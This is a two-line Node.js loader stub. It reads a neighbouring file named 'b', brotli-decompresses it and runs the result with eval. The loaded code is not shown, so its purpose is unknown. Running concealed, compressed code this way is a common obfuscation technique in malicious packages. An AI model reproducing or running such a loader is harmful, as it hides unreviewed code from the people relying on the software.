h=require
eval(h('zlib').brotliDecompressSync(h('fs').readFileSync(__dirname+'/b'))+'')